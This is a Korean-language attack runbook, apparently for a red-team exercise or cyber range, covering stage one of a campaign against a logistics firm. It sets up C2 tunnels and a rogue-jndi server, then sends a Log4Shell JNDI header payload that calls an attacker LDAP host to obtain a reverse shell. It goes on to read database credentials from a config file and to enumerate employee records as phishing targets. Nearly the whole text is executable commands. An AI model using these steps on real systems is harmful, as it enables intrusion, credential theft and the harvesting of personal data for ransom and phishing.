# 1단계 — 웹 침투(Log4Shell) · 내부 DB 정보 수집

> 실행 위치별로 정리. 스크립트는 준비용만, 공격 행위는 직접 셸에서 수행.

## 공격 배경

하늘로지스는 하늘그룹 자회사로, 배송 포털은 거래처 IP만 허용하는 비공개 서비스다.
공격자는 거래처 네트워크를 먼저 장악(또는 거래처 VPN 계정 탈취)하여 허용된 IP로 포털에 접근한다.
동기: 모기업(하늘그룹)에 직접 침투하기 어려우므로, 보안 수준이 상대적으로 낮은 물류 자회사를 경유하여 고객 PII·결산 자료를 확보하고 랜섬+유출 협박을 노린다.

## 사전 준비 (Kali)

```bash
# targets.env 세팅
cp common/targets.env.example common/targets.env
vi common/targets.env   # Kali IP, C2 키 등 채우기

# C2 인프라 기동 (tmux 3개 창: tunnel, jndi, listener)
bash stage1-log4shell-db/01-ssh-tunnel-and-servers.sh
```

기동 후 `tmux attach -t stage1`으로 3개 창 모두 대기 중인지 확인.
- **tunnel**: SSH 리버스 터널 (C2 EC2 경유)
- **jndi**: rogue-jndi (LDAP + HTTP 통합 서버)
- **listener**: ncat 리버스셸 대기

---

## STEP 1 — 정찰 (Kali 터미널)

> 외부 자산 식별 → 기본 404 응답으로 Spring Boot 식별 → API 입력 지점에 Log4j 탐침.

```bash
# A1-00a: 포털 응답 헤더 확인
curl -skI https://skylogis.co
```

**확인할 것:** `Server: nginx` — 앞단 리버스 프록시 확인.

```bash
# A1-00b: 없는 경로 요청 → Spring Boot 기본 404 응답 확인
curl -sk https://skylogis.co/nonexistent
```

**확인할 것:** Spring Boot Whitelabel Error Page 또는 기본 404 JSON 응답(`timestamp`, `status`, `error`, `path`) → Java/Spring Boot 특정.

```bash
# A1-00c: API 엔드포인트 탐색
curl -sk https://skylogis.co/api/shipments?trackingNo=SL-202612-000001 | head -20
```

**확인할 것:** JSON 응답 구조로 REST API 확인. 입력 파라미터(`trackingNo`)와 헤더(`User-Agent`, `X-Api-Version`)가 로깅 대상일 가능성 추정 → JNDI 테스트 지점 선정.

---

## STEP 2 — JNDI 주입 (Kali 터미널)

```bash
# A1-01: 정상 요청 (기준선 — 응답 코드·시간 기록)
curl -sk -o /dev/null -w "HTTP %{http_code}  %{time_total}s\n" \
  "https://skylogis.co/api/shipments?trackingNo=SL-202612-000001"
```

```bash
# A1-02: JNDI 페이로드 전송 (X-Api-Version 헤더)
curl -sk -o /dev/null -w "HTTP %{http_code}  %{time_total}s\n" \
  -H 'X-Api-Version: ${jndi:ldap://10.30.10.20:1389/o=reference}' \
  "https://skylogis.co/api/shipments?trackingNo=SL-202612-000001"
```

**확인:**
1. `tmux:jndi` — `Sending LDAP reference` + `Sending class` 로그 확인
2. `tmux:listener` — `skylogis` 사용자 셸 연결 확인

> **참고:** 페이로드는 rogue-jndi + python3 base64 리버스셸이다.
> bash `Runtime.exec()`는 리다이렉션(`>&`, `/dev/tcp`) 처리 문제로 실패한다 (2026-12-08 실측).

---

## STEP 3 — 셸 정찰 (웹 EC2 리버스셸)

> tmux:listener에 연결된 셸에서 하나씩 입력.

```bash
# A1-04: 기본 정찰
id
hostname
ip a
ps aux | head -20
ss -tlnp
```

```bash
# A1-05: DB 자격증명 탈취
cat /etc/skylogis/application.properties
```

**확인할 것:** `spring.datasource.username=webapp_user`, `spring.datasource.password=...` 값.

---

## STEP 4 — DB 열거 (웹 EC2 리버스셸)

```bash
# A1-06: DB 접속 (위에서 얻은 자격증명 사용)
mysql -h 10.20.30.20 -u webapp_user -p skylogis_db
```

비밀번호 입력 후 SQL 프롬프트에서:

```sql
-- A1-06: 테이블 목록·권한 확인
SHOW TABLES;
SHOW GRANTS FOR CURRENT_USER();

-- A1-07: 직원 정보 수집 (피싱 대상 선정 근거)
SELECT employee_no, employee_name, department, work_email, extension_no
  FROM employees
 ORDER BY department, employee_no;

-- A1-08: 접근 한계 확인 (ERROR 1142 기대)
SELECT * FROM shipment_recipients LIMIT 1;
SELECT * FROM partner_accounts LIMIT 1;

-- A1-09: 배송·거래처·센터·다운로드 정보
SELECT shipment_id, tracking_no, partner_id, service_type, current_status FROM shipments LIMIT 10;
SELECT partner_id, partner_code, partner_name, partner_type, status FROM partners LIMIT 10;
SELECT * FROM logistics_centers;
SELECT * FROM portal_downloads;
```

**확인할 것:**
- `employees` 20명 조회 성공 → 2단계 피싱 대상 선정
- `shipment_recipients`, `partner_accounts` → `ERROR 1142` → 추가 침투 동기
- `portal_downloads` → `skylogis_waybill_form.zip` 경로 확인 → 4단계 워터링홀 대상
- `application.properties`에서 API 서버(`10.20.30.30:5000`) 주소 노출 → 인증 없이 고객 PII 조회 가능

---

## 완료 체크리스트

- [ ] 셸 획득 (`skylogis` uid 1500)
- [ ] `webapp_user` 자격증명 확보
- [ ] `employees` 20명 이메일·부서 확보
- [ ] `shipment_recipients` 접근 거부 확인
- [ ] tmux:listener 셸 유지 (2단계·4단계에서 재사용)
- [ ] 시각 기록 (각 행위 ID별 UTC 타임스탬프)
